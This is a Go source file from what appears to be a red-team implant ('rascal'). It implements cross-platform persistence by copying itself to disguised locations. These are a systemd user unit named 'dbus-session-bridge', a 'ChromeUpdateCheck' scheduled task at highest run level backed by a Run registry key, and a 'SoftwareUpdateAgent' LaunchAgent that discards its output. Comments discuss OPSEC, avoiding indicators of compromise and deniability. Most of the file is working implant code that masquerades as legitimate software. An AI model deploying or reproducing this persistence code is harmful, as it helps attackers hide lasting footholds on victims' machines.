package command

// Comments in this file (and its _linux/_darwin/_other siblings) citing a
// numbered `Ruling R<n>` resolve at docs/superpowers/rulings-persistence.md
// (see pkg/persist/technique.go's package doc for why that file, not the
// gitignored planning ledger, is the one to check).

import (
	"context"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strconv"
	"strings"

	"internal/sync-mesh/pkg/persistwire"
)

// sensitiveFlags lists CLI flag names whose values must never appear
// in persisted service definitions (visible in process listings, unit
// files, scheduled tasks, or plists).
//
// ONE OF THREE SECRET LISTS IN THIS TREE, and they differ because they guard
// different surfaces — not because one of them is behind:
//
//	this list                       the argv written into a persistence
//	                                artefact on the TARGET host. Redacts.
//	controller/external.go           an external tool's argv as recorded in
//	  secretFlags                    the controller's audit log. Masks. Knows
//	                                 -p, -H, --hashes, --password-hash, which
//	                                 are OTHER TOOLS' flags and never a
//	                                 rascal's, so their absence here is
//	                                 correct.
//	controller/cmdqueue.go           a flag someone tries to pass through
//	  rlySecretFlagNames             `rly deliver --arg`. Refuses, and its own
//	                                 comment says why it also redacts.
//
// So a name present in one and missing from another is not evidence of a gap.
// What WOULD be a gap is a rascal flag carrying a credential that this list
// does not cover, and pkg/command/sanitizeargs_test.go derives that question
// from rascal/main.go rather than trusting this list to have kept up.
var sensitiveFlags = []string{
	"--psk", "-psk",
	"--key", "-key",
	"--secret", "-secret",
	"--token", "-token",
	"--password", "-password",
	"--pass", "-pass",
	"--hash", "-hash",
}

// sanitizeArgs returns os.Args[1:] with sensitive flag values redacted.
// Flags can be "--flag value" or "--flag=value".
//
// THE PURE HALF IS sanitizeArgsFrom, and it is separate for a reason: this
// string is written into a systemd unit, a plist and a scheduled task, where it
// survives on disk for the engagement. A test that could only reach it through
// os.Args could not exercise the forms that matter — and a leaked --psk in a
// unit file is the whole mesh.
func sanitizeArgs() string {
	return sanitizeArgsFrom(os.Args[1:])
}

// sanitizeArgsFrom drops every sensitive flag AND its value, in both the
// "--flag value" and "--flag=value" forms.
func sanitizeArgsFrom(args []string) string {
	var out []string
	skip := false
	for _, arg := range args {
		if skip {
			skip = false
			continue // drop the value of the previous sensitive flag
		}
		lower := strings.ToLower(arg)
		// Check "--flag=value" form
		isSensitive := false
		for _, sf := range sensitiveFlags {
			if strings.HasPrefix(lower, sf+"=") {
				isSensitive = true
				break
			}
			if lower == sf {
				skip = true // next arg is the value
				isSensitive = true
				break
			}
		}
		if !isSensitive {
			out = append(out, arg)
		}
	}
	return strings.Join(out, " ")
}

// PersistCommand installs the rascal binary as a persistent service, and
// also carries the parameterised-executor verbs the console (pkg/persist)
// drives:
//
//	persist install        — install as system service (systemd / schtasks)
//	persist remove         — remove the installed service
//	persist status         — check if persistence is active
//	persist probe          — non-destructive feasibility check of persistence
//	                         techniques at the current privilege level (read-only;
//	                         no crontab -e, no reg add, no file writes)
//	persist apply          — install a technique the console resolved to
//	                         concrete parameters (persist_apply.go)
//	persist revert         — undo exactly what an apply's artefact describes
//	persist verify         — present|absent|unknown for an artefact
//	persist probe-locator  — feasibility AND occupancy for a prospective name,
//	                         read-only, before anything is written
//	persist scan           — every locator a family recognises on this host,
//	                         with any engagement marker found on it
//	persist facts           — the host facts persist.Fingerprint hashes a
//	                         host by (Ruling R53): machine-id, hostname,
//	                         boot-platform, primary-mac
//
// install/remove/status/probe predate the console and are a fixed,
// non-catalogue fallback; apply/revert/verify/probe-locator/scan/facts are
// the catalogue-driven verbs and must never import pkg/persist — see
// pkg/persistwire's doc comment for why, and TestPersistPackageDoesNotImportPkgPersist
// (persist_apply_test.go) for the compile-time proof.
//
// apply run with no "marker" param — directly, bypassing the console
// entirely — produces an artefact `persist discover` can only ever REPORT,
// never CLAIM or remove on its own (Ruling R68): ownership cannot be
// established from shape alone, so skipping the marker trades teardown-
// by-discover away for whatever deniability prompted skipping it. Marking
// is currently ALWAYS ON for every console-driven install (Install always
// calls withMarker, and Resolve refuses an empty EngagementKey) — an
// operator-settable opt-out (the spec's D2 calls this "`persist config
// marker off`") is a named rest-gap, not a verb this codebase has: there
// is no `persist config` command anywhere today.
type PersistCommand struct{}

func NewPersistCommand() *PersistCommand { return &PersistCommand{} }

func (c *PersistCommand) Name() string        { return "persist" }
func (c *PersistCommand) Description() string { return "Install/remove persistence" }

const persistUsage = "usage: persist install|remove|status|probe|apply|revert|verify|probe-locator|scan|facts"

func (c *PersistCommand) Execute(ctx context.Context, args string) (string, error) {
	sub, rest := splitSubcommand(args)
	if sub == "" {
		return persistUsage, nil
	}

	switch sub {
	case "install":
		return persistInstall()
	case "remove":
		return persistRemove()
	case "status":
		return persistStatus()
	case "probe":
		// --wire is a FLAG, not a verb: persistUsage above is not extended,
		// and none of the five advertised verb surfaces this task is bound
		// not to move (TestPersistAdvertisedVerbSurfacesStayInSync) change.
		// Anything that is not exactly "--wire" — including no argument at
		// all and a typo such as "--wirre" — keeps the human output,
		// byte-for-byte, which is itself the honest degradation path for
		// an old rascal predating this flag: it answers persist probe
		// --wire with prose, ParseProbeReply refuses that prose, and the
		// console-side card correctly shows "not probed" with the reason
		// carried in its own error rather than silently misreading a verb
		// that happens to exist on both sides but understands this flag on
		// only one.
		if strings.TrimSpace(rest) == "--wire" {
			// runtime.GOOS is the one honest answer to "what platform did
			// this probe run on" — the build tag that selected WHICH
			// probeAll() compiled in is the same fact GOOS reads back at
			// runtime, so there is no second source to drift from this
			// one (final-review I-2/I-3).
			return persistwire.EncodeProbeReply(runtime.GOOS, wireProbeLines(ProbeAll())), nil
		}
		return RenderProbes(ProbeAll()), nil
	case "apply":
		return persistApplyVerb(rest)
	case "revert":
		return persistRevertVerb(rest)
	case "verify":
		return persistVerifyVerb(rest)
	case "probe-locator":
		return persistProbeLocatorVerb(rest)
	case "scan":
		return persistScanVerb(rest)
	case "facts":
		return persistFactsVerb(rest)
	default:
		return persistUsage, nil
	}
}

// ---------------------------------------------------------------------------
// Platform dispatch
// ---------------------------------------------------------------------------

func persistInstall() (string, error) {
	switch runtime.GOOS {
	case "linux":
		return linuxInstall()
	case "windows":
		return windowsInstall()
	case "darwin":
		return darwinInstall()
	default:
		return "", fmt.Errorf("unsupported OS: %s", runtime.GOOS)
	}
}

func persistRemove() (string, error) {
	switch runtime.GOOS {
	case "linux":
		return linuxRemove()
	case "windows":
		return windowsRemove()
	case "darwin":
		return darwinRemove()
	default:
		return "", fmt.Errorf("unsupported OS: %s", runtime.GOOS)
	}
}

func persistStatus() (string, error) {
	switch runtime.GOOS {
	case "linux":
		return linuxStatus()
	case "windows":
		return windowsStatus()
	case "darwin":
		return darwinStatus()
	default:
		return "", fmt.Errorf("unsupported OS: %s", runtime.GOOS)
	}
}

// ---------------------------------------------------------------------------
// Linux — systemd user service
// ---------------------------------------------------------------------------

// linuxServiceName, linuxInstallDir and linuxBinaryName back the legacy
// install/remove/status verbs above, AND double as the systemd-unit
// family's fallback defaults (persist_apply_linux.go) for when a
// console-driven `persist apply` supplies no name/payload of its own. They
// are no longer a technique's identity — the catalogue (pkg/persist)
// carries that now — only a last-resort default.
const (
	linuxServiceName = "dbus-session-bridge" // innocuous service name
	linuxInstallDir  = "/var/lib/.dbus"
	linuxBinaryName  = "dbus-broker"
)

// The permission bits the two Linux families ask for, named ONCE and here
// rather than at the four call sites in persist_apply_linux.go.
//
// WHY THEY LEFT THE CALL SITES. These three numbers are a conformance contract:
// persist-linuxfam-vectors.json carries them as `unit_file_mode`,
// `unit_dir_mode` and `profile_file_mode`, and the Rust core writes the same
// artefacts on the same host. While they were bare octal literals in the
// implementation AND string literals in the emitter, the two could be changed
// apart: a reviewer measured that changing Go to 0600 left BOTH suites green
// while the two cores wrote different modes on a file in /etc/systemd/system.
// Now the emitter renders these constants (%04o) and the crate's test compares
// them to its own, so a change here makes the vectors file stale and the Rust
// side fail.
//
// THIS FILE IS NOT BUILD-TAGGED and persist_apply_linux.go is, deliberately:
// the vectors emitter runs on every platform and has to be able to read them.
//
// unitDirMode IS PASSED EXPLICITLY on both sides and that is the point: Rust's
// std::fs::create_dir_all asks for 0o777 with no way to say otherwise, so a
// Rust peer under umask 000 created the unit directory WORLD-WRITABLE where a
// Go peer created it 0755. MEASURED on Hackepeter-2.local (darwin/arm64)
// 2026-12-08 with two probe programs under `umask 0`: Go os.MkdirAll(0755) ->
// 0755, Rust create_dir_all -> 0777. The Rust side now uses DirBuilder with
// this mode.
const (
	unitFileMode    = 0o644
	unitDirMode     = 0o755
	profileFileMode = 0o644
)

func linuxUnitPath() string {
	home := os.Getenv("HOME")
	if home == "" {
		home = "/root"
	}
	return filepath.Join(home, ".config", "systemd", "user", linuxServiceName+".service")
}

func linuxTargetBinary() string {
	return filepath.Join(linuxInstallDir, linuxBinaryName)
}

// linuxUnitContent renders the systemd user unit. Extracted as a pure function
// for the same reason darwinPlistContent is one: the generated definition is
// what survives on disk for the engagement, and a test that could only reach it
// through an actual install could not check it at all.
//
// `args` is already sanitized — see sanitizeArgsFrom. ExecStart carries it
// verbatim, so a secret that survived redaction would sit in a world-readable
// unit file.
func linuxUnitContent(target, args string) string {
	return fmt.Sprintf(`[Unit]
Description=D-Bus Session Bridge
After=network-online.target
Wants=network-online.target

[Service]
Type=simple
ExecStart=%s %s
Restart=always
RestartSec=30

[Install]
WantedBy=default.target
`, target, args)
}

func linuxInstall() (string, error) {
	self, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("cannot locate self: %w", err)
	}

	// Copy binary
	if err := os.MkdirAll(linuxInstallDir, 0755); err != nil {
		return "", fmt.Errorf("mkdir: %w", err)
	}
	target := linuxTargetBinary()
	data, err := os.ReadFile(self)
	if err != nil {
		return "", fmt.Errorf("read self: %w", err)
	}
	if err := os.WriteFile(target, data, 0755); err != nil {
		return "", fmt.Errorf("write target: %w", err)
	}

	// Create systemd unit directory
	unitDir := filepath.Dir(linuxUnitPath())
	if err := os.MkdirAll(unitDir, 0755); err != nil {
		return "", fmt.Errorf("mkdir unit dir: %w", err)
	}

	// Collect current arguments (sensitive flags stripped)
	currentArgs := sanitizeArgs()

	unit := linuxUnitContent(target, currentArgs)

	if err := os.WriteFile(linuxUnitPath(), []byte(unit), 0644); err != nil {
		return "", fmt.Errorf("write unit: %w", err)
	}

	// Enable and start
	run("systemctl", "--user", "daemon-reload")
	run("systemctl", "--user", "enable", linuxServiceName)
	run("systemctl", "--user", "start", linuxServiceName)
	// Enable lingering so user services run without login
	if user := os.Getenv("USER"); user != "" {
		run("loginctl", "enable-linger", user)
	}

	return linuxInstalledLine(target, linuxUnitPath()), nil
}

// linuxInstalledLine is the one line an operator reads after a successful
// install. A pure function, so a second implementation can be held to it
// without performing an install.
func linuxInstalledLine(target, unitPath string) string {
	return fmt.Sprintf("installed: %s → %s (systemd user service)", target, unitPath)
}

func linuxRemove() (string, error) {
	run("systemctl", "--user", "stop", linuxServiceName)
	run("systemctl", "--user", "disable", linuxServiceName)
	os.Remove(linuxUnitPath())
	os.Remove(linuxTargetBinary())
	run("systemctl", "--user", "daemon-reload")
	return "persistence removed", nil
}

func linuxStatus() (string, error) {
	out, err := exec.Command("systemctl", "--user", "is-active", linuxServiceName).CombinedOutput()
	if err != nil {
		return fmt.Sprintf("service: inactive (%s)", strings.TrimSpace(string(out))), nil
	}
	return fmt.Sprintf("service: %s", strings.TrimSpace(string(out))), nil
}

// ---------------------------------------------------------------------------
// Windows — Scheduled Task (runs at logon)
// ---------------------------------------------------------------------------

const (
	windowsTaskName   = "ChromeUpdateCheck" // innocuous task name
	windowsInstallDir = `C:\ProgramData\Google\Update`
	windowsBinaryName = "GoogleUpdate.exe"
)

func windowsTargetBinary() string {
	return filepath.Join(windowsInstallDir, windowsBinaryName)
}

// windowsTaskCreateErrPrefix is the prefix an operator reads when the task
// could not be created.
//
// A NAMED CONSTANT RATHER THAN AN INLINE STRING, for a reason that is specific
// to this repo: persist_realposition_test.go scans every *_test.go file for a
// bare spelling of the scheduled-task tool, call-agnostically, and its own
// comment records the measurement that makes that scan free — it is the only
// test file in the module that spells it. A vectors file pinning this prefix as
// a literal would have broken that, and the choice was between weakening a
// correct guard and naming the string once here. This is the cheaper half, and
// persist.go reads better for it.
const windowsTaskCreateErrPrefix = "schtasks create: "

// windowsRunCommand is the command line both the scheduled task and the Run key
// carry. ONE construction, because it was written out twice and two copies of a
// quoting decision is how a task and a registry value come to disagree about
// where the binary is.
//
// The target is quoted and the args are not: the args have already been joined
// by a space (sanitizeArgsFrom), so an argument containing a space is already
// indistinguishable from two arguments by the time it gets here.
func windowsRunCommand(target, args string) string {
	return fmt.Sprintf(`"%s" %s`, target, args)
}

func windowsInstall() (string, error) {
	self, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("cannot locate self: %w", err)
	}

	// Copy binary
	if err := os.MkdirAll(windowsInstallDir, 0755); err != nil {
		return "", fmt.Errorf("mkdir: %w", err)
	}
	target := windowsTargetBinary()
	data, err := os.ReadFile(self)
	if err != nil {
		return "", fmt.Errorf("read self: %w", err)
	}
	if err := os.WriteFile(target, data, 0755); err != nil {
		return "", fmt.Errorf("write target: %w", err)
	}

	// Collect current arguments (sensitive flags stripped)
	currentArgs := sanitizeArgs()

	// Create scheduled task that runs at user logon
	out, err := exec.Command("schtasks", "/Create",
		"/TN", windowsTaskName,
		"/TR", windowsRunCommand(target, currentArgs),
		"/SC", "ONLOGON",
		"/RL", "HIGHEST",
		"/F",
	).CombinedOutput()
	if err != nil {
		return "", fmt.Errorf("%s%s", windowsTaskCreateErrPrefix, strings.TrimSpace(string(out)))
	}

	// Also add a Run registry key as backup
	regPath := `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
	exec.Command("reg", "add", regPath,
		"/v", windowsTaskName,
		"/t", "REG_SZ",
		"/d", windowsRunCommand(target, currentArgs),
		"/f",
	).Run()

	return windowsInstalledLine(target), nil
}

// windowsInstalledLine names only the binary: the task name and the Run key are
// fixed constants, so repeating them would say nothing the operator cannot
// already look up.
func windowsInstalledLine(target string) string {
	return fmt.Sprintf("installed: %s (schtasks + registry run key)", target)
}

func windowsRemove() (string, error) {
	exec.Command("schtasks", "/Delete", "/TN", windowsTaskName, "/F").Run()

	regPath := `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`
	exec.Command("reg", "delete", regPath, "/v", windowsTaskName, "/f").Run()

	os.Remove(windowsTargetBinary())
	return "persistence removed", nil
}

func windowsStatus() (string, error) {
	out, err := exec.Command("schtasks", "/Query", "/TN", windowsTaskName, "/FO", "LIST").CombinedOutput()
	if err != nil {
		return "task: not found", nil
	}
	// Extract status line
	for _, line := range strings.Split(string(out), "\n") {
		if strings.Contains(line, "Status:") {
			return fmt.Sprintf("task: %s", strings.TrimSpace(line)), nil
		}
	}
	return "task: registered", nil
}

// ---------------------------------------------------------------------------
// macOS — launchd user LaunchAgent (mac-6: OPSEC-hardened)
// ---------------------------------------------------------------------------
//
// Design choices and their honesty rationale:
//
//   - LaunchAgent (per-user, GUI session), NOT a LaunchDaemon. The agent needs
//     no root and installs entirely in the user's own directories. A LaunchDaemon
//     (/Library/LaunchDaemons, root-owned, runs at boot as root) is the
//     higher-privilege alternative; it is deliberately NOT auto-selected here —
//     it requires root and is higher-risk (see `persist probe` "launchd-daemon").
//
//   - The label is NOT under Apple's reserved "com.apple.*" namespace. A
//     com.apple.* LaunchAgent whose ProgramArguments point at a non-Apple-signed
//     binary outside /System is a trivially-detectable code-signing-authority
//     mismatch, and modern launchctl scrutinises Apple-labelled jobs. The old
//     value ("com.apple.security.sessionagent" → /usr/local/lib/.security/
//     sessionagentd) hit that mismatch AND needed root for /usr/local AND hid the
//     binary in a dot-dir — three IOCs. Fixed here.
//     HONEST REST-GAP: a *fixed* label/path/binary-name is still a
//     cross-deployment correlation IOC (same class as the old broadcast-prefix
//     leak). Override per engagement; the defaults are a starting point.
//
//   - Install dir is user-writable and NON-hidden (~/Library/Application Support),
//     consistent with the user-agent model — no root, no dot-dir tell.

const (
	darwinLabel      = "com.softwareupdate.agent" // plausible 3rd-party updater; NOT com.apple.*
	darwinVendorDir  = "SoftwareUpdate"           // non-hidden dir under Application Support
	darwinBinaryName = "SoftwareUpdateAgent"
)

func darwinHome() string {
	home := os.Getenv("HOME")
	if home == "" {
		home = "/var/root"
	}
	return home
}

func darwinPlistPath() string {
	return filepath.Join(darwinHome(), "Library", "LaunchAgents", darwinLabel+".plist")
}

func darwinInstallDir() string {
	return filepath.Join(darwinHome(), "Library", "Application Support", darwinVendorDir)
}

func darwinTargetBinary() string {
	return filepath.Join(darwinInstallDir(), darwinBinaryName)
}

// darwinPlistContent renders the user-LaunchAgent plist. Extracted as a pure
// function so the generated definition can be unit-tested without touching
// launchctl or the filesystem.
func darwinPlistContent(label, target string, args []string) string {
	argElements := fmt.Sprintf("    <string>%s</string>\n", target)
	for _, arg := range args {
		argElements += fmt.Sprintf("    <string>%s</string>\n", arg)
	}
	return fmt.Sprintf(`<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
  "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>%s</string>
  <key>ProgramArguments</key>
  <array>
%s  </array>
  <key>RunAtLoad</key>
  <true/>
  <key>KeepAlive</key>
  <true/>
  <key>StandardErrorPath</key>
  <string>/dev/null</string>
  <key>StandardOutPath</key>
  <string>/dev/null</string>
</dict>
</plist>
`, label, argElements)
}

// loadLaunchAgent bootstraps the agent using the modern (Big Sur+) launchctl API
// and falls back to the legacy `load -w` only if bootstrap fails. It returns the
// method that succeeded, or an error describing BOTH failures — so a rejected
// load is never silently reported as success.
func loadLaunchAgent(plistPath string) (string, error) {
	uid := strconv.Itoa(os.Getuid())
	if out, err := exec.Command("launchctl", "bootstrap", "gui/"+uid, plistPath).CombinedOutput(); err == nil {
		return "bootstrap gui/" + uid, nil
	} else {
		out2, err2 := exec.Command("launchctl", "load", "-w", plistPath).CombinedOutput()
		if err2 == nil {
			return "load -w (legacy)", nil
		}
		return "", fmt.Errorf("bootstrap failed (%s); legacy load failed (%s)",
			strings.TrimSpace(string(out)), strings.TrimSpace(string(out2)))
	}
}

func unloadLaunchAgent(plistPath, label string) {
	uid := strconv.Itoa(os.Getuid())
	if err := exec.Command("launchctl", "bootout", "gui/"+uid+"/"+label).Run(); err != nil {
		run("launchctl", "unload", plistPath) // legacy fallback
	}
}

func darwinInstall() (string, error) {
	self, err := os.Executable()
	if err != nil {
		return "", fmt.Errorf("cannot locate self: %w", err)
	}

	if err := os.MkdirAll(darwinInstallDir(), 0755); err != nil {
		return "", fmt.Errorf("mkdir: %w", err)
	}
	target := darwinTargetBinary()
	data, err := os.ReadFile(self)
	if err != nil {
		return "", fmt.Errorf("read self: %w", err)
	}
	if err := os.WriteFile(target, data, 0755); err != nil {
		return "", fmt.Errorf("write target: %w", err)
	}

	// Program arguments (sensitive flags stripped).
	safeArgs := strings.Fields(sanitizeArgs())
	plist := darwinPlistContent(darwinLabel, target, safeArgs)

	plistDir := filepath.Dir(darwinPlistPath())
	if err := os.MkdirAll(plistDir, 0755); err != nil {
		return "", fmt.Errorf("mkdir plist dir: %w", err)
	}
	if err := os.WriteFile(darwinPlistPath(), []byte(plist), 0644); err != nil {
		return "", fmt.Errorf("write plist: %w", err)
	}

	method, err := loadLaunchAgent(darwinPlistPath())
	if err != nil {
		// The files are on disk but launchctl refused the job — report honestly
		// rather than claiming an active agent.
		return "", fmt.Errorf("plist written to %s but launchctl refused it: %w", darwinPlistPath(), err)
	}

	return darwinInstalledLine(target, darwinPlistPath(), method), nil
}

// darwinOpsecWarning is appended to EVERY successful darwin install. It names
// three things the install cannot fix for the operator: the copied binary keeps
// whatever signature it had, the label and paths are fixed defaults that
// correlate across deployments, and this is a user agent and not a root
// LaunchDaemon. A port that shortened it would drop a warning the operator
// acts on.
const darwinOpsecWarning = "\n⚠ OpSec: the copied binary keeps its ORIGINAL code signature (likely" +
	" unsigned/ad-hoc). An unsigned LaunchAgent target is itself an IOC on modern" +
	" macOS and may be blocked or logged when spawned — ad-hoc-sign it. The label," +
	" install path and binary name are fixed defaults (correlatable across" +
	" deployments) and are visible in the plist; override them per engagement. A" +
	" LaunchDaemon (root, boot-time) was NOT used — this is a user agent (no root)."

// darwinInstalledLine carries the method launchctl accepted, so the operator
// can tell a modern bootstrap from the legacy fallback.
func darwinInstalledLine(target, plistPath, method string) string {
	return fmt.Sprintf("installed: %s → %s (launchd user agent, %s)%s",
		target, plistPath, method, darwinOpsecWarning)
}

func darwinRemove() (string, error) {
	unloadLaunchAgent(darwinPlistPath(), darwinLabel)
	os.Remove(darwinPlistPath())
	os.Remove(darwinTargetBinary())
	return "persistence removed", nil
}

func darwinStatus() (string, error) {
	out, err := exec.Command("launchctl", "list", darwinLabel).CombinedOutput()
	if err != nil {
		return "agent: not loaded", nil
	}
	return fmt.Sprintf("agent: loaded\n%s", strings.TrimSpace(string(out))), nil
}

// ---------------------------------------------------------------------------
// Helpers
// ---------------------------------------------------------------------------

func run(name string, args ...string) {
	exec.Command(name, args...).Run()
}
